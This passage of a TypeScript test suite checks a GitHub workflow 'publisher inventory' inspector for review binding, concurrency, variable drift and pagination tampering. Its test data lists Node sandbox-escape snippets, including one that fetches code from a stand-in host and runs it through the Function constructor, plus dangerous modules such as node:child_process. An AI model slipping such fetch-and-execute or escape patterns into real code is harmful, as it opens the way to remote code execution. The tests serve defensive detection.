  { name: 'running job cancelled', job: { group: 'auxiliary', 'cancel-in-progress': true }, allowed: false },
  { name: 'implicit single queue', job: { group: 'auxiliary', 'cancel-in-progress': false }, allowed: false },
  { name: 'preserved auxiliary group', job: { group: 'auxiliary', queue: 'max', 'cancel-in-progress': false }, allowed: true },
  { name: 'preserved auxiliary default cancellation', job: { group: 'auxiliary', queue: 'max' }, allowed: true },
  { name: 'unresolved dynamic cancellation', job: { group: 'auxiliary', queue: 'max', 'cancel-in-progress': '${{ false }}' }, allowed: false },
  { name: 'inherited root lane', job: undefined, allowed: true },
])('publisher-inventory-C34: root serialization also validates job preservation, $name', async row => {
  const workflow = `on: push\nconcurrency: ${JSON.stringify(sharedLane)}\njobs:\n  inspect:\n`
    + (row.job === undefined ? '' : `    concurrency: ${JSON.stringify(row.job)}\n`) + '    steps:\n      - run: printf reviewed\n';
  const f = fixture({ workflow }); f.document.workflows[0].disposition = 'serialized-producer'; f.seal();
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'incompatible-producer' });
});
it.each([
  { name: 'job-only shared lane', root: false, job: true, called: false, unsafe: false },
  { name: 'callee-only shared lane', root: false, job: false, called: true, unsafe: false },
  { name: 'callee-only shared lane with default cancellation', root: false, job: false, called: true, unsafe: false, omitCancellation: true },
  { name: 'caller root inherited by callee', root: true, job: false, called: false, unsafe: false },
  { name: 'callee drops pending writer despite caller lane', root: true, job: false, called: false, unsafe: true },
])('publisher-inventory-C34: reachable reusable workflow preservation, $name', async row => {
  const policy = row.omitCancellation ? { group: sharedLane.group, queue: sharedLane.queue } : sharedLane;
  const concurrency = (enabled: boolean) => enabled ? `concurrency: ${JSON.stringify(policy)}\n` : '';
  const child = fixturePosixShells(`on: { workflow_call: {} }\n${concurrency(row.called)}jobs:\n  publish:\n`
    + (row.unsafe ? '    concurrency: { group: auxiliary, queue: single, cancel-in-progress: false }\n' : '')
    + '    steps:\n      - run: printf reviewed\n');
  const workflow = `on: push\n${concurrency(row.root)}jobs:\n  inspect:\n`
    + (row.job ? `    concurrency: ${JSON.stringify(sharedLane)}\n` : '')
    + `    uses: owner/reuse/.github/workflows/child.yml@${'a'.repeat(40)}\n`;
  const f = fixture({ workflow, programs: [{ id: 'child', path: '.github/workflows/child.yml', kind: 'reusable-workflow', content: child },
    { id: 'shell', path: '.github/workflows/child.yml', kind: 'shell-program', content: child }],
    edges: [{ from: 'workflow-ci', to: 'child', role: 'uses:inspect' }, { from: 'child', to: 'shell', role: 'run:publish:1' }] });
  // Authenticate the external callee without accidentally adding it as a
  // second destination workflow in this complete-reader fixture.
  const path = '.github/workflows/child.yml', commit = 'a'.repeat(40);
  f.files.delete(path);
  const targetTree = f.retain(f.files), externalTree = f.retain(new Map([[path, child]]));
  f.commits.set(f.proposal.destination.head, targetTree); f.commits.set(commit, externalTree);
  f.document.destination.tree = f.observed.tree = targetTree;
  for (const unit of f.document.units) {
    if (unit.id === 'workflow-ci') unit.tree = targetTree;
    else Object.assign(unit, { repository: 'owner/reuse', repositoryId: 71, commit, tree: externalTree });
  }
  f.seal(); const original = f.request.getMockImplementation()!;
  f.request.mockImplementation(async (route, parameters) => {
    if (parameters.owner !== 'owner' || parameters.repo !== 'reuse') return original(route, parameters);
    if (route === 'GET /repos/{owner}/{repo}') return { data: { id: 71, full_name: 'owner/reuse' } };
    return original(route, { ...parameters, repo: 'project' });
  });
  f.document.workflows[0].disposition = 'serialized-producer'; f.seal();
  if (row.unsafe) await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'incompatible-producer' });
  else await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
});

it.each(['job', 'step'] as const)('publisher-inventory-C30: rejects an unbound variable context used only by a %s condition', async location => {
  const f = conditionalFixture(location);
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'binding-mismatch' });
});

it.each(['job', 'step'] as const)('publisher-inventory-C30: a bound variable-only %s condition becomes stale when its value changes', async location => {
  const f = conditionalFixture(location, true);
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview');
  f.setMode('publish');
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'binding-mismatch' });
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

it('publisher-inventory-C30: a verified empty namespace becomes stale when a condition variable is created', async () => {
  const f = conditionalFixture('job'); f.setMode(undefined); bindVariableContext(f, {});
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview');
  f.request.mockClear(); f.setMode('publish');
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'binding-mismatch' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});

it.each(['digest', 'source commit', 'source content'] as const)(
  'publisher-inventory-C30: the complete namespace witness rejects a substituted %s', async fault => {
    const f = conditionalFixture('job', true), source = f.document.units.find(unit => unit.id === 'workflow-ci')!;
    const record = f.document.inputs.find(input => input.input === 'vars-context')!;
    record.sourceFingerprint = fault === 'digest' ? '0'.repeat(64) : publisherInventorySha256({
      kind: 'publisher-inventory-variable-context', source: { repositoryId: source.repositoryId,
        commit: fault === 'source commit' ? '8'.repeat(40) : source.commit, path: source.path,
        contentSha256: fault === 'source content' ? '0'.repeat(64) : source.contentSha256 },
      variables: { effectiveVariablesSha256: publisherInventorySha256({ MODE: { origin: 'repository-variable', value: 'observe' } }) } });
    f.seal(); await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'binding-mismatch' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  });

it('publisher-inventory-C30: changed namespace evidence requires a different exact operation approval', async () => {
  const before = conditionalFixture('job', true), after = conditionalFixture('job');
  after.setMode('publish'); bindVariableContext(after, { MODE: { origin: 'repository-variable', value: 'publish' } });
  const first = await before.inspectComplete(), second = await after.inspectComplete();
  expect(after.document.units).toEqual(before.document.units);
  expect(after.locator.documentSha256).not.toBe(before.locator.documentSha256);
  const plan = (f: typeof before, snapshot: typeof first) => planSetupPublisherInstallation(f.proposal, snapshot.inspection,
    '11111111-1111-4111-8111-111111111111');
  expect(plan(after, second).approvalDigest).not.toBe(plan(before, first).approvalDigest);
});

it('publisher-inventory-C30: namespace binding also covers a variable used only by other execution metadata', async () => {
  const f = conditionalFixture('concurrency', true);
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview');
  f.setMode('publish'); await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'binding-mismatch' });
});

it('publisher-inventory-C35: condition-variable drift during real preview stops approval before delivery', async () => {
  const source = conditionalFixture('job', true), f = reviewedOperation(source);
  f.present.mockImplementation(async () => { source.setMode('publish'); });
  await expect(f.execute()).rejects.toMatchObject({ reason: 'stale' });
  expect(f.confirm).toHaveBeenCalledTimes(1); expect(f.apply).not.toHaveBeenCalled();
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

it.each(['tree', 'commit', 'branch'] as const)(
  'publisher-inventory-C36: condition-variable drift after %s stops the next real delivery phase', async effect => {
    const f = conditionalFixture('step', true), state = controlledDelivery(f, completed => {
      if (completed === effect) f.setMode('publish');
    });
    const directory = await mkdtemp(join(tmpdir(), 'publisher-inventory-condition-moved-'));
    try {
      const journal = new SetupPublisherJournalAdapter(directory);
      await expect(executeControlledInstallation(f, journal)).rejects.toMatchObject({ reason: 'stale', retained: { status: 'partial' } });
      const phases = ['tree', 'commit', 'branch'], count = phases.indexOf(effect) + 1;
      expect(f.request.mock.calls.filter(([route]) => route.startsWith('POST '))).toHaveLength(count);
      expect((await journal.load(state.operation))!.effects).toEqual(phases.slice(0, count));
    } finally { await rm(directory, { recursive: true, force: true }); }
  }, 30_000);


it.each([
  'globalThis["Function"]("return 1")();',
  '(function () {})["constructor"]("return 1")();',
  '(async () => {}).constructor("return 1")();',
  '(function* () {}).constructor("yield 1")();',
  'const F = Function; F("return 1")();',
  'Reflect.construct(Function, ["return 1"])();',
  'new Proxy(Function, {})("return 1")();',
  'const { constructor: F } = (() => {}); F("return 1")();',
  'const f = () => {}; f["con" + "structor"]("return 1")();',
  'const f = () => {}; f["con\\u0073tructor"]("return 1")();',
  'Object.getPrototypeOf(async () => {}).constructor("return 1")();',
  'Object.getOwnPropertyDescriptor(() => {}, "constructor").value("return 1")();',
  'const O = Object; O.getPrototypeOf(() => {}).constructor("return 1")();',
  'function unrelated() { const Function = value => value; } Function("return 1")();',
  'function unrelated() { const globalThis = {}; } globalThis.Function("return 1")();',
  'function leak() { return this; } leak()["Function"]("return 1")();',
  'function leak() { "use\\x20strict"; return this; } leak()["Function"]("return 1")();',
  'function leak() { return arguments.callee.caller.arguments[1]; } leak()("node:fs");',
  'arguments[1]("node:fs");',
  'const loader = require; loader("node:fs");',
  'require.resolve("./helper.js");',
  'module.require("node:fs");',
  'const m = module; m.require("node:fs");',
  'process.getBuiltinModule("node:vm");',
  'const p = process; p.getBuiltinModule("node:vm");',
  'Error.prepareStackTrace = (_error, frames) => frames; new Error().stack[0].getThis();',
  'const frame = {}; frame.getFunction()();',
  'fetch("https://unbound.invalid/program").then(r => r.text()).then(source => globalThis["Function"](source)());',
  'import(process.env.MODULE);',
  'import("data:text/javascript,console.log(1)");',
  'import("./helper.js", { with: { type: "json" } });',
  'require("./helper.js", {});',
  'const = ;',
] as const)('publisher-inventory-C27: parsed Node closure rejects an unbound execution capability: %s', async program => {
  const f = nodeAction(program);
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});

it.each(['node:inspector', 'node:inspector/promises', 'node:repl', 'node:vm', 'node:module', 'node:v8', 'node:sqlite',
  'node:wasi', 'node:child_process', 'node:worker_threads', 'node:test'])(
  'publisher-inventory-C27: native module %s cannot hide executable input behind a static import', async dependency => {
    const f = nodeAction(`import * as capability from ${JSON.stringify(dependency)}; console.log(capability);`);
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  });

it.each([
  'console.log("Function require eval constructor import");',
  'function Function(value) { return value; } console.log(Function("data"));',
  'function local(module) { return module.value; } console.log(local({ value: 1 }));',
  'const globalThis = { value: 1 }; console.log(globalThis.value);',
  'class Record { #value = 1; constructor() { this.other = 1; } read() { return this.#value; } } console.log(new Record().read());',
  '"use strict"; function value() { return this; } console.log(value());',
  'function value() { "use strict"; return this; } console.log(value());',
  'const value = () => this; console.log(value());',
  'const value = { ["literal"]: 1 }; console.log(Object.keys(value));',
  'console.log([9][0]);',
  'module.exports = { value: 1 };',
  'export const value = 1;',
  'console.log(import.meta.url);',
  'console.log(process.env.MODE);',
] as const)('publisher-inventory-C27: parsed source preserves a closed data-only Node program: %s', async program => {
  const f = nodeAction(program, undefined, program === 'console.log(process.env.MODE);' ? 'env: { MODE: controlled }\n' : '');
  if (program === 'console.log(process.env.MODE);') bindRootEnvironment(f, { MODE: 'controlled' });
  const snapshot = await f.inspectComplete();
  expect(planSetupPublisherInstallation(f.proposal, snapshot.inspection, '11111111-1111-4111-8111-111111111111').status).toBe('review');
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

it('publisher-inventory-C27: a fixed in-memory oracle proves indirect construction executes the unbound program', async () => {
  const program = 'fetch("https://owned.invalid/program").then(r => r.text()).then(source => globalThis["Function"](source)());';
  const context = { fetch: async () => ({ text: async () => 'globalThis.observed = "unbound";' }), observed: undefined as string | undefined };
  await expect(nodeAction(program).inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(context.observed).toBeUndefined();
  await runInNewContext(program, context);
  expect(context.observed).toBe('unbound');
});

it.each([['within', 3333, 61], ['within depth', 1, 61], ['node limit', 3334, 1], ['depth limit', 1, 62]] as const)(
  'publisher-inventory-C27: parsed source has a closed structural bound: %s', async (label, statements, nesting) => {
    const program = label === 'within' || label === 'node limit' ? 'void 0;\n'.repeat(statements)
      : `const value = ${'['.repeat(nesting)}0${']'.repeat(nesting)};`;
    const f = nodeAction(program);
    if (label === 'within' || label === 'within depth') await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview');
    else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  });

it('publisher-inventory-C27: distinct static dependencies retain executable source order', async () => {
  const main = 'import { first } from "./first.js"; export { second } from "./second.js"; console.log(first);';
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    programs: [{ id: 'action', path: 'action/action.yml', kind: 'action', content: 'name: Owned\nruns:\n  using: node24\n  main: main.js\n' },
      { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: main },
      { id: 'first', path: 'action/first.js', kind: 'node-entrypoint', content: 'export const first = 1;' },
      { id: 'second', path: 'action/second.js', kind: 'node-entrypoint', content: 'export const second = 2;' }],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' },
      { from: 'main', to: 'first', role: 'import:1' }, { from: 'main', to: 'second', role: 'import:2' }] });
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview');
  for (const edge of f.document.edges.filter(edge => edge.from === 'main')) edge.role = edge.role === 'import:1' ? 'import:2' : 'import:1';
  f.seal(); await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
});

it.each(['build_linux', '_build'])(
  'publisher-inventory-C30: actual complete reader binds effective input to a valid job ID: %s', async job => {
    const workflow = `on: push\njobs:\n  ${job}:\n    env:\n      MODE: reviewed\n    steps:\n      - run: printf reviewed\n`;
    const f = fixture({ workflow, programs: [{ id: 'job-shell', path: workflowPath, kind: 'shell-program', content: workflow }],
      edges: [{ from: 'workflow-ci', to: 'job-shell', role: `run:${job}:1` }] });
    const source = f.document.units.find(unit => unit.id === 'workflow-ci')!;
    const anchor = { workflow: workflowPath, job, step: 0, input: 'env:MODE', origin: 'job-env' as const };
    f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
      kind: 'publisher-inventory-input-source', source: { repositoryId: source.repositoryId, commit: source.commit,
        path: source.path, contentSha256: source.contentSha256 }, definition: 'reviewed', effectiveEnvironment: { MODE: 'reviewed' },
      callerInputs: {}, variables: {} }) }); f.seal();
    const snapshot = await f.inspectComplete();
    expect(planSetupPublisherInstallation(f.proposal, snapshot.inspection, '11111111-1111-4111-8111-111111111111').status).toBe('review');
  });

it.each(['author', 'committer', 'publisher', 'creator'])(
  'publisher-inventory-C12: a User account recorded as the evidence %s cannot approve it independently', async role => {
    const f = fixture(), preparer = { id: 9, login: 'preparer', type: 'User' }, reviewer = { id: 17, login: 'reviewer', type: 'User' };
    f.setPreparingCommits([{ sha: head, author: role === 'author' ? reviewer : preparer, committer: role === 'committer' ? reviewer : preparer }]);
    f.setActivity([{ id: 202, ref: 'refs/heads/feature/inventory-review', before: evidenceBase, after: head,
      activity_type: 'push', actor: role === 'publisher' ? reviewer : preparer },
    { id: 201, ref: 'refs/heads/feature/inventory-review', before: '0'.repeat(40), after: evidenceBase,
      activity_type: 'branch_creation', actor: role === 'creator' ? reviewer : preparer }]);
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'review-required' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/activity'))).toBe(true);
    expect(f.request.mock.calls.some(([route, parameters]) => route.endsWith('/permission')
      && parameters.owner === 'owner' && parameters.username === 'reviewer')).toBe(false);
  });

it('publisher-inventory-C12: a bracket-suffixed Bot preparer does not hide an independent User approval', async () => {
  const f = fixture(), bot = { id: 19, login: 'owned-automation[bot]', type: 'Bot' };
  f.setPreparingCommits([{ sha: head, author: bot, committer: bot }]);
  f.setActivity([{ id: 202, ref: 'refs/heads/feature/inventory-review', before: evidenceBase, after: head,
    activity_type: 'push', actor: bot }, { id: 201, ref: 'refs/heads/feature/inventory-review', before: '0'.repeat(40), after: evidenceBase,
    activity_type: 'branch_creation', actor: bot }]);
  await expect(f.inspectComplete()).resolves.toMatchObject({ inspection: { installation: { inventoryReview: { approvals: [{ actorId: 17 }] } } } });
  expect(f.request.mock.calls.some(([route, parameters]) => route.endsWith('/permission') && parameters.username === bot.login)).toBe(false);
});
it('publisher-inventory-C12: bracket-suffixed Bot reviews neither approve nor veto an independent User decision', async () => {
  const f = fixture(), human = { id: 101, user: { id: 17, login: 'reviewer', type: 'User' }, state: 'APPROVED',
    submitted_at: '2026-11-28T00:00:00Z', commit_id: head, body: marker(f.document) };
  const bot = { ...human, id: 102, user: { id: 19, login: 'owned-automation[bot]', type: 'Bot' } };
  for (const state of ['APPROVED', 'CHANGES_REQUESTED']) {
    f.setReviews([human, { ...bot, state }]);
    await expect(f.inspectComplete()).resolves.toMatchObject({ inspection: { installation: { inventoryReview: { approvals: [{ actorId: 17 }] } } } });
  }
  f.setReviews([bot]);
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'review-required' });
  expect(f.request.mock.calls.some(([route, parameters]) => route.endsWith('/permission') && parameters.username === bot.user.login)).toBe(false);
});
it('publisher-inventory-C15: changed publication principals change the exact approval while source and reviewer stay fixed', async () => {
  const f = fixture(), before = await f.inspectComplete();
  const preparer = { id: 9, login: 'preparer', type: 'User' }, publisher = { id: 19, login: 'publisher', type: 'User' };
  f.setActivity([{ id: 204, ref: 'refs/heads/feature/inventory-review', before: 'a'.repeat(40), after: head, activity_type: 'force_push', actor: publisher },
    { id: 203, ref: 'refs/heads/feature/inventory-review', before: head, after: 'a'.repeat(40), activity_type: 'force_push', actor: publisher },
    { id: 202, ref: 'refs/heads/feature/inventory-review', before: evidenceBase, after: head, activity_type: 'push', actor: preparer },
    { id: 201, ref: 'refs/heads/feature/inventory-review', before: '0'.repeat(40), after: evidenceBase, activity_type: 'branch_creation', actor: preparer }]);
  const after = await f.inspectComplete();
  expect(after.inspection.installation.inventoryReview!.documentSha256).toBe(before.inspection.installation.inventoryReview!.documentSha256);
  expect(after.inspection.installation.inventoryReview!.decisionsSha256).not.toBe(before.inspection.installation.inventoryReview!.decisionsSha256);
  const operation = '11111111-1111-4111-8111-111111111111';
  expect(planSetupPublisherInstallation(f.proposal, after.inspection, operation).approvalDigest)
    .not.toBe(planSetupPublisherInstallation(f.proposal, before.inspection, operation).approvalDigest);
});

it.each([0, 251, 1.5, '1', null, undefined])(
  'publisher-inventory-C50: an incomplete or unsupported commit count cannot establish preparation: %s', async count => {
    const f = fixture(); f.pull.commits = count;
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'review-unavailable' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/pulls/{pull_number}/commits'))).toBe(false);
  });

it.each(['missing author', 'missing committer', 'invalid account', 'unsafe login', 'unknown account type',
  'wrong head', 'duplicate commit', 'inconsistent identity', 'incomplete page', 'overfull page', 'non-array page'])(
  'publisher-inventory-C50: malformed commit provenance blocks the complete reader: %s', async fault => {
    const f = fixture(), actor = { id: 9, login: 'preparer', type: 'User' };
    const commit: Record<string, unknown> = { sha: head, author: actor, committer: actor };
    if (fault === 'missing author') commit.author = null;
    if (fault === 'missing committer') commit.committer = null;
    if (fault === 'invalid account') commit.author = { ...actor, id: 0 };
    if (fault === 'unsafe login') commit.author = { ...actor, login: 'bad/name' };
    if (fault === 'unknown account type') commit.author = { ...actor, type: 'Organization' };
    if (fault === 'wrong head') commit.sha = 'a'.repeat(40);
    if (fault === 'inconsistent identity') commit.committer = { ...actor, login: 'different-account' };
    if (fault === 'incomplete page') f.pull.commits = 2;
    let values: unknown = [commit];
    if (fault === 'duplicate commit') { f.pull.commits = 2; values = [commit, commit]; }
    if (fault === 'overfull page') {
      f.pull.commits = 101;
      values = Array.from({ length: 101 }, (_, index) => ({ ...commit,
        sha: index === 100 ? head : (index + 1).toString(16).padStart(40, '0') }));
    }
    if (fault === 'non-array page') values = {};
    const original = f.request.getMockImplementation()!;
    f.request.mockImplementation(async (route, parameters) => route.endsWith('/pulls/{pull_number}/commits')
      ? { data: values } : original(route, parameters));
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'review-unavailable' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  });

it('publisher-inventory-C50: the complete250-commit boundary is read through all three authenticated pages', async () => {
  const f = fixture(), actor = { id: 9, login: 'preparer', type: 'User' };
  f.pull.commits = 250;
  f.setPreparingCommits(Array.from({ length: 250 }, (_, index) => ({ sha: index === 249 ? head : (index + 1).toString(16).padStart(40, '0'),
    author: actor, committer: actor })));
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview');
  expect(f.request.mock.calls.filter(([route]) => route.endsWith('/pulls/{pull_number}/commits')).map(([, parameters]) => parameters.page)).toEqual([1, 2, 3]);
});

it.each(['missing creation', 'unpublished head', 'foreign ref', 'duplicate event', 'malformed event', 'invalid before',
  'invalid after', 'unknown activity', 'unknown actor', 'empty page', 'overfull page', 'non-array page'])(
  'publisher-inventory-C50: incomplete or contradictory publication history stays unverified: %s', async fault => {
    const f = fixture(), actor = { id: 9, login: 'preparer', type: 'User' };
    const push: Record<string, unknown> = { id: 202, ref: 'refs/heads/feature/inventory-review', before: evidenceBase, after: head,
      activity_type: 'push', actor };
    const creation = { id: 201, ref: push.ref, before: '0'.repeat(40), after: evidenceBase, activity_type: 'branch_creation', actor };
    if (fault === 'unpublished head') push.after = 'a'.repeat(40);
    if (fault === 'foreign ref') push.ref = 'refs/heads/unrelated';
    if (fault === 'malformed event') push.id = 0;
    if (fault === 'invalid before') push.before = 'not-a-sha';
    if (fault === 'invalid after') push.after = 'not-a-sha';
    if (fault === 'unknown activity') push.activity_type = 'unrecognized';
    if (fault === 'unknown actor') push.actor = null;
    let values: unknown = fault === 'missing creation' ? [push] : [push, creation];
    if (fault === 'duplicate event') values = [push, { ...creation, id: push.id }];
    if (fault === 'empty page') values = [];
    if (fault === 'overfull page') {
      const states = [head, ...Array.from({ length: 100 }, (_, index) => (index + 1).toString(16).padStart(40, '0'))];
      values = Array.from({ length: 101 }, (_, index) => ({ ...push, id: 301 + index, after: states[index],
        before: index === 100 ? '0'.repeat(40) : states[index + 1], activity_type: index === 100 ? 'branch_creation' : 'push' }));
    }
    if (fault === 'non-array page') values = {};
    const original = f.request.getMockImplementation()!;
    f.request.mockImplementation(async (route, parameters) => route.endsWith('/activity') ? { data: values } : original(route, parameters));
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'review-unavailable' });
  });

const publicationLink = (cursor: string) => '<https://api.github.com/repos/owner/project/activity?'
  + new URLSearchParams({ ref: 'refs/heads/feature/inventory-review', per_page: '100', direction: 'desc', after: cursor }) + '>; rel="next"';

it('publisher-inventory-C50: authenticated cursor pagination includes a publishing actor on a later page', async () => {
  const f = fixture(), original = f.request.getMockImplementation()!, actor = { id: 9, login: 'preparer', type: 'User' };
  f.request.mockImplementation(async (route, parameters) => {
    if (!route.endsWith('/activity')) return original(route, parameters);
    if (parameters.after === undefined) return { data: [{ id: 202, ref: 'refs/heads/feature/inventory-review', before: evidenceBase,
      after: head, activity_type: 'push', actor }], headers: { link: publicationLink('second') } };
    expect(parameters.after).toBe('second');
    return { data: [{ id: 201, ref: 'refs/heads/feature/inventory-review', before: '0'.repeat(40), after: evidenceBase,
      activity_type: 'branch_creation', actor: { id: 17, login: 'reviewer', type: 'User' } }], headers: {} };
  });
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'review-required' });
  expect(f.request.mock.calls.filter(([route]) => route.endsWith('/activity'))).toHaveLength(2);
});

it.each([
  ['foreign origin', publicationLink('second').replace('api.github.com', 'example.invalid')],
  ['foreign repository', publicationLink('second').replace('/owner/project/', '/other/project/')],
  ['different ref', publicationLink('second').replace('inventory-review', 'other')],
  ['changed page size', publicationLink('second').replace('per_page=100', 'per_page=99')],
  ['changed direction', publicationLink('second').replace('direction=desc', 'direction=asc')],
  ['URL credentials', publicationLink('second').replace('https://', 'https://user:password@')],
  ['fragment', publicationLink('second').replace('>;', '#fragment>;')],
  ['duplicate query', publicationLink('second').replace('>;', '&ref=other>;')],
  ['extra query', publicationLink('second').replace('>;', '&token=unreviewed>;')],
  ['ambiguous cursor', publicationLink('second').replace('>;', '&before=other>;')],
  ['empty cursor', publicationLink('')],
  ['long cursor', publicationLink('x'.repeat(2049))],
  ['control cursor', publicationLink('\u0000')],
  ['malformed URL', '<not-a-url>; rel="next"'],
  ['duplicate relation', publicationLink('one') + ',' + publicationLink('two')],
  ['unknown relation', publicationLink('second').replace('rel="next"', 'rel="unknown"')],
  ['non-text header', 12],
  ['oversized header', 'x'.repeat(16_385)],
] as const)('publisher-inventory-C50: pagination cannot substitute a different authenticated activity scope: %s', async (_fault, link) => {
  const f = fixture(), original = f.request.getMockImplementation()!;
  f.request.mockImplementation(async (route, parameters) => {
    const response = await original(route, parameters);
    return route.endsWith('/activity') ? { data: response.data, headers: { link: link as unknown as string } } : response;
  });
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'review-unavailable' });
  expect(f.request.mock.calls.filter(([route]) => route.endsWith('/activity'))).toHaveLength(1);
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

it.each(['repeated cursor', 'pagination exhausted', 'empty continuing page'])(
  'publisher-inventory-C50: incomplete activity pagination never becomes complete authority: %s', async fault => {
    const f = fixture(), original = f.request.getMockImplementation()!; let calls = 0;
    f.request.mockImplementation(async (route, parameters) => {
      if (!route.endsWith('/activity')) return original(route, parameters);
      calls++;
      return { data: fault === 'empty continuing page' ? [] : [{ id: 300 + calls, ref: 'refs/heads/feature/inventory-review',
        before: calls.toString(16).padStart(40, '0'),
        after: calls === 1 ? head : (calls - 1).toString(16).padStart(40, '0'),
        activity_type: 'push', actor: { id: 9, login: 'preparer', type: 'User' } }],
      headers: { link: publicationLink(fault === 'repeated cursor' ? 'same' : String(calls)) } };
    });
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'review-unavailable' });
    expect(calls).toBe(fault === 'pagination exhausted' ? 10 : fault === 'repeated cursor' ? 2 : 1);
  });

it.each(['non-object page', 'overfull page', 'missing actor', 'unsafe login', 'unknown actor category',
  'unknown review state', 'non-text body', 'non-text submission', 'invalid commit'] as const)(
  'publisher-inventory-C50: malformed authenticated review protocol blocks authority: %s', async fault => {
    const f = fixture(), original = f.request.getMockImplementation()!;
    f.request.mockImplementation(async (route, p) => {
      const result = await original(route, p); if (!route.endsWith('/reviews')) return result;
      const rows = JSON.parse(JSON.stringify(result.data)) as Record<string, unknown>[];
      if (fault === 'non-object page') return { data: {} };
      if (fault === 'overfull page') return { data: Number(p.page) === 1
        ? Array.from({ length: 101 }, (_, index) => ({ ...rows[0], id: index + 1 })) : [] };
      if (fault === 'missing actor') rows[0].user = undefined;
      else if (fault === 'unsafe login') (rows[0].user as Record<string, unknown>).login = 'reviewer/another';
      else if (fault === 'unknown actor category') (rows[0].user as Record<string, unknown>).type = 'FutureActor';
      else if (fault === 'unknown review state') rows[0].state = 'FUTURE';
      else if (fault === 'non-text body') rows[0].body = {};
      else if (fault === 'non-text submission') rows[0].submitted_at = 1;
      else rows[0].commit_id = 'main';
      return { data: rows };
    });
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'review-unavailable' });
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/permission'))).toBe(false);
  });
it.each(['commits', 'activity', 'reviews'] as const)(
  'publisher-inventory-C50: review-2eb a complete100-record %s page remains valid', async collection => {
    const f = fixture(), actor = { id: 9, login: 'preparer', type: 'User' };
    if (collection === 'commits') {
      f.pull.commits = 100;
      f.setPreparingCommits(Array.from({ length: 100 }, (_, index) => ({
        sha: index === 99 ? head : (index + 1).toString(16).padStart(40, '0'), author: actor, committer: actor,
      })));
    } else if (collection === 'activity') f.setActivity([
      ...Array.from({ length: 99 }, (_, index) => ({ id: 301 + index, ref: 'refs/heads/feature/inventory-review',
        before: index === 98 ? evidenceBase : (index + 1).toString(16).padStart(40, '0'),
        after: index === 0 ? head : index.toString(16).padStart(40, '0'), activity_type: 'push', actor })),
      { id: 201, ref: 'refs/heads/feature/inventory-review', before: '0'.repeat(40), after: evidenceBase,
        activity_type: 'branch_creation', actor },
    ]);
    else f.setReviews(Array.from({ length: 100 }, (_, index) => ({ id: index + 1,
      user: { id: 17, login: 'reviewer', type: 'User' }, state: 'APPROVED',
      submitted_at: '2026-11-28T00:00:00Z', commit_id: head, body: marker(f.document) })));
    await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
    const suffix = collection === 'commits' ? '/pulls/{pull_number}/commits' : collection === 'activity' ? '/activity' : '/reviews';
    expect(f.request.mock.calls.filter(([route]) => route.endsWith(suffix)).length).toBe(collection === 'reviews' ? 2 : 1);
  });

it('publisher-inventory-C50: contradictory activity transitions cannot prove complete preparation', async () => {
  const f = fixture(), actor = { id: 9, login: 'preparer', type: 'User' };
  f.setActivity([
    { id: 203, ref: 'refs/heads/feature/inventory-review', before: 'a'.repeat(40), after: head, activity_type: 'push', actor },
    { id: 202, ref: 'refs/heads/feature/inventory-review', before: evidenceBase, after: head, activity_type: 'push', actor },
    { id: 201, ref: 'refs/heads/feature/inventory-review', before: '0'.repeat(40), after: evidenceBase,
      activity_type: 'branch_creation', actor },
  ]);
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'review-unavailable' });
